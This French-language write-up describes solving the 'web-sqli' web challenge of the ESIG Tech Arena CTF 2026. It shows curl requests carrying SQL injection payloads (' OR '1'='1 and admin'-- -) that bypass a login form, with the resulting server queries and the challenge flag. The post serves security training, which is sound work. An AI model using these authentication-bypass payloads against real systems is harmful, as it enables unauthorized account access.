---
title: "ESIG Tech Arena CTF 2026 : web-sqli"
description: "Un contournement d'authentification classique avec un commentaire SQL."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | ESIG Tech Arena CTF 2026 |
| **Catégorie** | Web |
| **Équipe** | Chibrax2000 |
| **Points** | 100 |
| **Cible** | `https://chal-19-web-sqli.ctf.esig.tg` |
| **Flag** | `ESIGctf{squ1_byp4ss_cl4ss1k}` |
| **Résolu par** | **Dooom** |

---

---

## 1. Reconnaissance

La page de connexion affiche un formulaire classique :

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-sqli/image_16.png)
{: .shadow .rounded-10 }

Une première tentative de requête avec des noms de champs devinés (`identifiant`, `mot_de_passe`) a échoué avec une erreur **405 Method Not Allowed**, révélant au passage le vrai code source du formulaire :

```html
<form method="POST">
Identifiant: <input name="user"><br>
Mot de passe: <input name="pass" type="password"><br>
<input type="submit" value="Se connecter">
</form>
```

-> Les paramètres réels sont **`user`** et **`pass`**, pas ceux devinés initialement.

## 2. Confirmation de l'injection

Une fois les bons noms de champs identifiés, test d'une injection SQL basique dans le champ `pass` :

```bash
curl -X POST https://chal-19-web-sqli.ctf.esig.tg/login \
  -d "user=admin&pass=' OR '1'='1"
```

**Résultat :**

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-sqli/image_17.png)
{: .shadow .rounded-10 }

```

Bienvenue, agent_dupont
Compte agent standard. Le flag est reserve a l'admin.
```

L'injection fonctionne, mais elle connecte au **premier compte de la table** (probablement trié par ID), pas spécifiquement à l'admin. La requête backend est vraisemblablement de la forme :

```sql
SELECT * FROM users WHERE user='$user' AND pass='$pass'
```

Avec `OR '1'='1'`, la condition devient toujours vraie sur chaque ligne testée, donc le moteur retourne la première correspondance.

## 3. Ciblage précis du compte admin

Pour obtenir spécifiquement le compte admin, injection dans le champ `user` avec un commentaire SQL neutralisant la vérification du mot de passe :

```bash
curl -X POST https://chal-19-web-sqli.ctf.esig.tg/login \
  -d "user=admin'-- -&pass=x"
```

**Requête interprétée côté serveur :**

```sql
SELECT * FROM users WHERE user='admin'-- -' AND pass='x'
```

Le `--` (suivi d'un espace ou d'un caractère) commente tout ce qui suit dans la requête SQL. La clause `AND pass='x'` n'est donc jamais évaluée : seule la condition `user='admin'` compte.

**Résultat :** connexion réussie en tant qu'admin -> obtention du flag.

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-sqli/image_18.png)
{: .shadow .rounded-10 }

## 4. Points clés à retenir

- **Toujours vérifier le code source du formulaire** avant de deviner les noms de paramètres une erreur 405/400 peut cacher une simple faute de nommage plutôt qu'un vrai blocage.
- **`OR '1'='1'`** est utile pour confirmer qu'une injection existe, mais ne cible aucun compte précis : il retourne la première ligne correspondante.
- **`user'--`**  est la technique à privilégier quand on veut cibler un compte précis (ici admin) : elle neutralise uniquement la vérification du mot de passe, sans dépendre de l'ordre des lignes en base.
- Le choix entre `-`, `- -`, `#` (MySQL) dépend du SGBD et de la présence ou non d'un espace requis après le commentaire.

## 5. Flag

```
ESIGctf{squ1_byp4ss_cl4ss1k}
```

---

*Challenge résolu par **Dooom***
